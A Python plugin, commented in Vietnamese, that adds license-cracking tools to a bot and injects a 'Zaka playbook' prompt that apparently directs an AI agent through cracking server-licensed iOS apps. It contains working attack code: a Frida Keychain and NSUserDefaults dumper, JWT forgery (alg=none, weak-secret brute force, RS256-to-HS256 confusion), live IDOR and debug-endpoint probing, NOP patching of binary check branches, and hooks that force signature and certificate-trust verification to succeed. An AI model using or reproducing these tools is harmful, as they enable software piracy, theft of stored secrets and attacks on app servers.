# zaka_tools.py — playbook 6 lớp của Zaka: objc dump, JWT, IDOR, debug endpoints,
# NOP fail-branch, integrity hooks, decode key ẩn. Tự gắn vào ToolBox41 khi bot khởi động.
from __future__ import annotations
import asyncio, base64, binascii, hashlib, hmac, json, os, re, shutil, subprocess, time
from pathlib import Path
from typing import Any, Dict, List

import requests

try:
    import capstone  # type: ignore
    HAS_CAPSTONE = True
except Exception:
    capstone = None  # type: ignore
    HAS_CAPSTONE = False

_BOT_NS: Dict[str, Any] = {}

EXTRA_SPECS: List[Dict[str, Any]] = [
    {"name": "objc_dump_defaults", "description": "Sinh script Frida dump NSUserDefaults + Keychain.",
     "args": {}},
    {"name": "jwt_attack", "description": "Phân tích JWT: alg=none, HS256 brute, RS256→HS256 confusion.",
     "args": {"token": "string", "wordlist": "string|null", "pubkey_pem": "string|null"}},
    {"name": "idor_probe", "description": "Dò IDOR trên URL bằng cách xoay giá trị param.",
     "args": {"url": "string", "param": "string", "method": "string=POST",
              "body": "object|null", "values": "string=auto"}},
    {"name": "debug_endpoint_scan", "description": "Quét endpoint debug/staging còn sống.",
     "args": {"base": "string"}},
    {"name": "nop_fail_branch", "description": "Tìm nhánh điều kiện (cbz/b.eq…) và đề xuất patch NOP/invert.",
     "args": {"path": "string", "offset": "int", "size": "int=256",
              "arch": "string=arm64", "apply": "bool=false"}},
    {"name": "integrity_bypass_hooks", "description": "Sinh script Frida hook SecKeyVerifySignature/CC_SHA256/SecTrustEvaluateWithError.",
     "args": {"bundle_id": "string|null"}},
    {"name": "decode_hidden_keys", "description": "Thử base64/XOR để lộ key ẩn trong binary.",
     "args": {"path": "string", "min_len": "int=8"}},
]

ZAKA_PROMPT = """

[ZAKA PLAYBOOK — 6 LỚP RE]
Khi app dùng server license, đi đúng thứ tự:
B0. Phân loại: UDID signed / Tool license (JWT/HMAC) / FairPlay. Phần lớn là Tool license → đi B1.
B1. Trinh sát: gen_frida_hook (SSL); run_shell mitmproxy; objc_dump_defaults (NSUserDefaults + Keychain).
B2. Bóc app: strings + extract_keys + search_symbol; nếu có JWT → jwt_attack; debug_endpoint_scan trên domain app.
B3. Khai thác: frida_hook_method (hook client); firestore_hijack / gen_mock_server; idor_probe cho ?udid/?order_id; offline grace → hook NSDate.
B4. Patch binary: disassemble + nop_fail_branch để NOP nhánh fail; mov w0,#1; ret = 20008052c0035fd6; hoặc inject dylib.
B5. Chống integrity: integrity_bypass_hooks (SecKeyVerifySignature→0, CC_SHA256 log, SecTrustEvaluateWithError→1).
B6. Server key SOP: serverkey_scan → serverkey_crack (chống crash: patch chỉ trong __text, offset phải align 4, expect sai thì dừng, không xoá FairPlay khi binary còn mã hoá, UDID guard).
B7. Sửa source đa ngôn ngữ trong zip: srcpatch_list → srcpatch_zip (C/.m/.h/Swift/Python, backup + validate + diff từng file).
"""


def _esc(s: str) -> str:
    tokens = ("{mode_hint}", "{max_steps}", "{catalog}")
    for t in tokens:
        s = s.replace(t, f"\x00{t[1:-1]}\x00")
    s = s.replace("{", "{{").replace("}", "}}")
    for t in tokens:
        s = s.replace(f"\x00{t[1:-1]}\x00", t)
    return s


def build_prompt_suffix(uses_format: bool) -> str:
    return _esc(ZAKA_PROMPT) if uses_format else ZAKA_PROMPT


# ─── helpers ────────────────────────────────────────────────────────────────
def _b64url_dec(s: str) -> bytes:
    s = s + "=" * (-len(s) % 4)
    return base64.urlsafe_b64decode(s.encode())


def _b64url_enc(b: bytes) -> str:
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()


def _user_dir(uid: int) -> Path:
    return _BOT_NS["user_dir"](uid)


# ─── 1. objc_dump_defaults ──────────────────────────────────────────────────
FRIDA_DEFAULTS = r"""// V89 Zaka — dump NSUserDefaults + Keychain
// frida -U -f <bundle> -l dump_defaults.js --no-pause
if (ObjC.available) {
  try {
    const UD = ObjC.classes.NSUserDefaults;
    const d = UD.standardUserDefaults().dictionaryRepresentation();
    const ks = d.allKeys();
    console.log('[NSUserDefaults] count=' + ks.count());
    for (let i = 0; i < ks.count(); i++) {
      const k = ks.objectAtIndex_(i);
      const v = d.objectForKey_(k);
      console.log('  ' + k + ' = ' + v);
    }
  } catch (e) { console.log('[-] defaults: ' + e); }
  try {
    const SecItemCopyMatching = new NativeFunction(
      Module.findExportByName('Security', 'SecItemCopyMatching'),
      'int', ['pointer', 'pointer']);
    const NSMutableDictionary = ObjC.classes.NSMutableDictionary;
    const NSString = ObjC.classes.NSString;
    const NSNumber = ObjC.classes.NSNumber;
    const q = NSMutableDictionary.alloc().init();
    q.setObject_forKey_(NSString.stringWithString_('genp'), NSString.stringWithString_('class'));
    q.setObject_forKey_(NSNumber.numberWithBool_(true), NSString.stringWithString_('r_Attributes'));
    q.setObject_forKey_(NSString.stringWithString_('m_All'), NSString.stringWithString_('m_Limit'));
    const outPtr = Memory.alloc(Process.pointerSize);
    outPtr.writePointer(ptr(0));
    const rc = SecItemCopyMatching(q.handle, outPtr);
    if (rc === 0) {
      const arr = new ObjC.Object(outPtr.readPointer());
      console.log('[Keychain] count=' + arr.count());
      for (let i = 0; i < arr.count(); i++) console.log('  ' + arr.objectAtIndex_(i).toString());
    } else console.log('[Keychain] status=' + rc);
  } catch (e) { console.log('[-] keychain: ' + e); }
}
"""


def _h_objc_dump_defaults(self, args: Dict[str, Any]) -> str:
    uid = self.user_id
    path = _user_dir(uid) / f"dump_defaults_{int(time.time())}.js"
    path.write_text(FRIDA_DEFAULTS, "utf-8")
    return f"✅ {path}\nChạy: frida -U -f <bundle_id> -l {path.name}\n```\n{FRIDA_DEFAULTS[:1200]}\n```"


# ─── 2. jwt_attack ──────────────────────────────────────────────────────────
WEAK_JWT_SECRETS = [
    "secret", "password", "123456", "changeme", "admin", "key", "license",
    "jwt", "token", "test", "dev", "vip", "premium", "supersecret", "mysecret",
    "your-256-bit-secret", "secretkey", "s3cr3t", "qwerty", "letmein",
]


def _jwt_try_hs256(token: str, secrets: List[str]) -> str | None:
    parts = token.split(".")
    if len(parts) != 3:
        return None
    signing = f"{parts[0]}.{parts[1]}".encode()
    sig = parts[2]
    for s in secrets:
        mac = hmac.new(s.encode(), signing, hashlib.sha256).digest()
        if _b64url_enc(mac) == sig:
            return s
    return None


def _h_jwt_attack(self, args: Dict[str, Any]) -> str:
    token = str(args.get("token") or "").strip()
    if not token:
        return "❌ thiếu token (JWT có dạng header.payload.sig)"
    parts = token.split(".")
    if len(parts) < 2:
        return "❌ không phải JWT (cần 2-3 phần)"
    try:
        header = json.loads(_b64url_dec(parts[0]))
        payload = json.loads(_b64url_dec(parts[1]))
    except Exception as e:
        return f"❌ decode JWT lỗi: {e}"
    lines = ["📜 Header: " + json.dumps(header, ensure_ascii=False),
             "📜 Payload: " + json.dumps(payload, ensure_ascii=False)]
    alg = str(header.get("alg") or "")
    lines.append(f"🔐 alg = {alg}")

    if alg.lower() == "none":
        crafted = f"{_b64url_enc(json.dumps(header).encode())}." \
                  f"{_b64url_enc(json.dumps(payload).encode())}."
        lines.append("✅ alg=none → dùng token không chữ ký:")
        lines.append(crafted)
        return "\n".join(lines)

    wordlist = list(WEAK_JWT_SECRETS)
    wl_path = args.get("wordlist")
    if wl_path:
        try:
            more = [x.strip() for x in Path(str(wl_path)).read_text("utf-8", "replace").splitlines() if x.strip()]
            wordlist = more + wordlist
        except Exception as e:
            lines.append(f"⚠️ wordlist không đọc được: {e}")
    if alg.upper().startswith("HS"):
        hit = _jwt_try_hs256(token, wordlist)
        if hit:
            lines.append(f"🔥 Tìm được secret HS256: `{hit}`")
        else:
            lines.append("❌ Không khớp secret yếu trong danh sách nội bộ.")
            if shutil.which("hashcat"):
                lines.append("💡 Có hashcat: chạy `hashcat -m 16500 jwt.txt rockyou.txt`")
    elif alg.upper().startswith("RS"):
        lines.append("ℹ️ RS256 — thử key confusion: nếu có pubkey, ký HS256 bằng public key.")
        pubkey = args.get("pubkey_pem")
        if pubkey:
            try:
                pub_bytes = Path(str(pubkey)).read_bytes() if Path(str(pubkey)).exists() else str(pubkey).encode()
                h2 = dict(header); h2["alg"] = "HS256"
                signing = f"{_b64url_enc(json.dumps(h2).encode())}.{_b64url_enc(json.dumps(payload).encode())}"
                mac = hmac.new(pub_bytes, signing.encode(), hashlib.sha256).digest()
                lines.append("✅ Token HS256 ký bằng public key (confusion):")
                lines.append(signing + "." + _b64url_enc(mac))
            except Exception as e:
                lines.append(f"⚠️ pubkey lỗi: {e}")
    else:
        lines.append(f"ℹ️ alg `{alg}` chưa có chiến thuật tự động.")
    return "\n".join(lines)


# ─── 3. idor_probe ──────────────────────────────────────────────────────────
DEFAULT_IDOR_VALUES = ["0", "1", "2", "admin", "test", "00000000-0000-0000-0000-000000000000"]


def _h_idor_probe(self, args: Dict[str, Any]) -> str:
    url = str(args.get("url") or "").strip()
    param = str(args.get("param") or "").strip()
    if not url or not param:
        return "❌ cần url + param (vd /api/license?udid=... param=udid)"
    method = str(args.get("method") or "POST").upper()
    body = args.get("body") or {}
    if isinstance(body, str):
        try: body = json.loads(body)
        except Exception: body = {"raw": body}
    values = args.get("values") or DEFAULT_IDOR_VALUES
    if isinstance(values, str):
        values = [v.strip() for v in values.split(",") if v.strip()]
    headers = {"Content-Type": "application/json", "User-Agent": "V89-IDOR/1.0"}
    base_sig = None
    lines = [f"🎯 IDOR trên {url} · param={param} · method={method} · {len(values)} giá trị"]
    for v in values:
        body2 = dict(body); body2[param] = v
        try:
            if method == "GET":
                r = requests.get(url, params=body2, headers=headers, timeout=10)
            else:
                r = requests.request(method, url, json=body2, headers=headers, timeout=10)
            text = (r.text or "")[:240].replace("\n", " ")
            sig = (r.status_code, len(r.text or ""))
            flag = ""
            if base_sig is None:
                base_sig = sig
            elif sig != base_sig:
                flag = "  ← KHÁC"
            lines.append(f"  [{v}] HTTP {r.status_code} len={len(r.text or '')}{flag}\n    {text}")
            time.sleep(0.4)
        except Exception as e:
            lines.append(f"  [{v}] lỗi: {type(e).__name__}")
    return "\n".join(lines)


# ─── 4. debug_endpoint_scan ─────────────────────────────────────────────────
DEBUG_PATHS = [
    "/api", "/api/", "/api/v1", "/api/v1/debug", "/debug", "/test", "/internal",
    "/actuator", "/actuator/env", "/actuator/health", "/actuator/mappings",
    "/graphql", "/openapi.json", "/swagger.json", "/swagger-ui.html",
    "/api-docs", "/v2/api-docs", "/.well-known/openapi.json", "/api/health",
]


def _h_debug_endpoint_scan(self, args: Dict[str, Any]) -> str:
    base = str(args.get("base") or "").strip().rstrip("/")
    if not base:
        return "❌ cần base URL (vd https://app.example.com)"
    if not base.startswith(("http://", "https://")):
        base = "https://" + base
    headers = {"User-Agent": "V89-EPSCAN/1.0"}
    lines = [f"🔎 Quét {len(DEBUG_PATHS)} path trên {base}"]
    for p in DEBUG_PATHS:
        url = base + p
        try:
            r = requests.get(url, headers=headers, timeout=6, allow_redirects=False)
            if r.status_code in (401, 403) or r.status_code < 404:
                snippet = (r.text or "")[:160].replace("\n", " ")
                lines.append(f"  [{r.status_code}] {p} · {snippet}")
        except Exception:
            pass
    if len(lines) == 1:
        lines.append("  (không có endpoint nào phản hồi khác 404)")
    return "\n".join(lines)


# ─── 5. nop_fail_branch ─────────────────────────────────────────────────────
ARM64_COND = ("b.eq", "b.ne", "b.cs", "b.hs", "b.cc", "b.lo", "b.mi", "b.pl",
              "b.vs", "b.vc", "b.hi", "b.ls", "b.ge", "b.lt", "b.gt", "b.le",
              "cbz", "cbnz", "tbz", "tbnz")
X86_COND = ("je", "jne", "jz", "jnz", "jg", "jl", "jge", "jle", "ja", "jb", "jae",
            "jbe", "js", "jns", "jo", "jno", "jp", "jnp")
INVERT = {
    "b.eq": "b.ne", "b.ne": "b.eq", "b.cs": "b.cc", "b.cc": "b.cs",
    "b.hs": "b.lo", "b.lo": "b.hs", "b.mi": "b.pl", "b.pl": "b.mi",
    "b.vs": "b.vc", "b.vc": "b.vs", "b.hi": "b.ls", "b.ls": "b.hi",
    "b.ge": "b.lt", "b.lt": "b.ge", "b.gt": "b.le", "b.le": "b.gt",
}
ARM64_NOP = bytes.fromhex("1f2003d5")


def _h_nop_fail_branch(self, args: Dict[str, Any]) -> str:
    if not HAS_CAPSTONE:
        return "❌ cần capstone: pip install capstone"
    path = Path(str(args.get("path") or ""))
    if not path.exists():
        return f"❌ không thấy file: {path}"
    offset = int(args.get("offset") or 0)
    size = int(args.get("size") or 256)
    arch = str(args.get("arch") or "arm64").lower()
    apply_ = bool(args.get("apply"))
    data = path.read_bytes()
    chunk = data[offset: offset + size]
    if not chunk:
        return "❌ vùng đọc rỗng"

    if arch == "arm64":
        md = capstone.Cs(capstone.CS_ARCH_ARM64, capstone.CS_MODE_ARM)
        cond_mn = ARM64_COND
    elif arch in ("x64", "x86_64"):
        md = capstone.Cs(capstone.CS_ARCH_X86, capstone.CS_MODE_64)
        cond_mn = X86_COND
    else:
        return "❌ arch chỉ hỗ trợ arm64 / x64"

    lines = [f"🔬 {path.name} offset={offset:#x} size={size} arch={arch}"]
    hits = []
    for ins in md.disasm(chunk, offset):
        if ins.mnemonic in cond_mn:
            if arch == "arm64":
                patch_nop = ARM64_NOP
                inv = INVERT.get(ins.mnemonic)
            else:
                patch_nop = b"\x90" * len(ins.bytes)
                inv = None
            hits.append((ins, patch_nop, inv))
            inv_note = f"invert → {inv}" if inv else "nop-only"
            lines.append(
                f"  {ins.address:#x}: {ins.bytes.hex():<10} {ins.mnemonic:<6} {ins.op_str:<16} "
                f"patch_nop={patch_nop.hex()} ({inv_note})"
            )
    if not hits:
        lines.append("  (không thấy nhánh điều kiện nào trong vùng)")
        return "\n".join(lines)

    if apply_:
        new_data = bytearray(data)
        for ins, patch_nop, _inv in hits:
            at = ins.address
            new_data[at: at + len(patch_nop)] = patch_nop
        path.write_bytes(bytes(new_data))
        lines.append(f"✅ Đã áp NOP cho {len(hits)} nhánh vào {path.name}")
    else:
        lines.append("ℹ️ Chưa apply. Thêm apply=true để ghi thật (đã có file gốc nếu chạy patch_bytes trước).")
    return "\n".join(lines)


# ─── 6. integrity_bypass_hooks ──────────────────────────────────────────────
FRIDA_INTEGRITY = r"""// V89 Zaka — chống integrity check
// frida -U -f <bundle> -l integrity_bypass.js --no-pause
(function () {
  'use strict';
  const SecKeyVerifySignature = Module.findExportByName('Security', 'SecKeyVerifySignature');
  if (SecKeyVerifySignature) {
    Interceptor.attach(SecKeyVerifySignature, {
      onLeave(r) { console.log('[+] SecKeyVerifySignature -> 0 (errSecSuccess)'); r.replace(ptr(0)); }
    });
  }
  const SecKeyVerifySignatureWithAlgorithm = Module.findExportByName('Security', 'SecKeyVerifySignatureWithAlgorithm');
  if (SecKeyVerifySignatureWithAlgorithm) {
    Interceptor.attach(SecKeyVerifySignatureWithAlgorithm, {
      onLeave(r) { r.replace(ptr(0)); }
    });
  }
  const SecTrustEvaluateWithError = Module.findExportByName('Security', 'SecTrustEvaluateWithError');
  if (SecTrustEvaluateWithError) {
    Interceptor.replace(SecTrustEvaluateWithError,
      new NativeCallback(function () { return 1; }, 'bool', ['pointer', 'pointer']));
  }
  const CC_SHA256 = Module.findExportByName(null, 'CC_SHA256');
  if (CC_SHA256) {
    Interceptor.attach(CC_SHA256, {
      onEnter(args) {
        try { this.dataPtr = args[0]; this.len = args[1].toInt32(); this.outPtr = args[2]; } catch (e) {}
      },
      onLeave(r) {
        try {
          console.log('[CC_SHA256] len=' + this.len + ' out=' + ptr(this.outPtr));
        } catch (e) {}
      }
    });
  }
  console.log('[V89] integrity hooks active');
})();
"""


def _h_integrity_bypass_hooks(self, args: Dict[str, Any]) -> str:
    path = _user_dir(self.user_id) / f"integrity_bypass_{int(time.time())}.js"
    path.write_text(FRIDA_INTEGRITY, "utf-8")
    return f"✅ {path}\nChạy: frida -U -f <bundle_id> -l {path.name}\n```\n{FRIDA_INTEGRITY[:1200]}\n```"


# ─── 7. decode_hidden_keys ──────────────────────────────────────────────────
B64_RE = re.compile(rb"[A-Za-z0-9+/=_-]{16,512}")
PRINTABLE_RE = re.compile(rb"[\x20-\x7e]")


def _is_printable(data: bytes, ratio: float = 0.85) -> bool:
    if not data:
        return False
    return len(PRINTABLE_RE.findall(data)) / len(data) >= ratio


def _xor_single(data: bytes) -> List[bytes]:
    hits = []
    for key in range(1, 256):
        xored = bytes(b ^ key for b in data)
        if _is_printable(xored):
            hits.append(xored)
    return hits


def _h_decode_hidden_keys(self, args: Dict[str, Any]) -> str:
    path = Path(str(args.get("path") or ""))
    if not path.exists():
        return f"❌ không thấy file: {path}"
    min_len = int(args.get("min_len") or 8)
    data = path.read_bytes()
    lines = [f"🔓 Quét key ẩn trong {path.name} (min_len={min_len})"]
    found = 0

    for m in B64_RE.finditer(data):
        raw = m.group(0)
        if len(raw) < max(16, min_len * 2):
            continue
        try:
            pad = raw + b"=" * (-len(raw) % 4)
            dec = base64.urlsafe_b64decode(pad)
            if _is_printable(dec) and len(dec) >= min_len:
                lines.append(f"  b64 @{m.start():#x}: {dec[:120].decode('utf-8', 'replace')}")
                found += 1
        except Exception:
            pass
        try:
            dec2 = base64.b64decode(raw, validate=False)
            if _is_printable(dec2) and len(dec2) >= min_len:
                s = dec2[:120].decode("utf-8", "replace")
                if s not in "\n".join(lines):
                    lines.append(f"  b64s @{m.start():#x}: {s}")
                    found += 1
        except Exception:
            pass
        if found >= 40:
            break

    # XOR single-byte trên các token đủ dài
    for m in re.finditer(rb"[\x20-\x7e]{%d,64}" % max(min_len, 12), data):
        raw = m.group(0)
        for x in _xor_single(raw):
            s = x.decode("utf-8", "replace")
            if any(k in s.lower() for k in ("license", "http", "key", "vip", "secret", "token")):
                lines.append(f"  xor @{m.start():#x}: {s[:120]}")
                found += 1
                break
        if found >= 60:
            break

    if found == 0:
        lines.append("  (không thấy key ẩn dạng base64/XOR đơn giản)")
    return "\n".join(lines)


HANDLERS = {
    "objc_dump_defaults": _h_objc_dump_defaults,
    "jwt_attack": _h_jwt_attack,
    "idor_probe": _h_idor_probe,
    "debug_endpoint_scan": _h_debug_endpoint_scan,
    "nop_fail_branch": _h_nop_fail_branch,
    "integrity_bypass_hooks": _h_integrity_bypass_hooks,
    "decode_hidden_keys": _h_decode_hidden_keys,
}


def register(ns: Dict[str, Any]) -> None:
    """Gắn 7 tool vào ToolBox41 + TOOL_SPECS của bot.py."""
    global _BOT_NS
    _BOT_NS = ns
    specs = ns.get("TOOL_SPECS")
    box_cls = ns.get("ToolBox41")
    if not isinstance(specs, list) or box_cls is None:
        print("[zaka_tools] không thấy TOOL_SPECS / ToolBox41 — bỏ qua")
        return
    have = {s.get("name") for s in specs if isinstance(s, dict)}
    for s in EXTRA_SPECS:
        if s["name"] not in have:
            specs.append(s)
    orig_init = box_cls.__init__
    def patched_init(self, *a, **kw):
        orig_init(self, *a, **kw)
        for name, fn in HANDLERS.items():
            if name not in self.handlers:
                self.handlers[name] = fn.__get__(self, box_cls)
    box_cls.__init__ = patched_init
    print(f"[zaka_tools] đã gắn {len(EXTRA_SPECS)} tool vào ToolBox41")
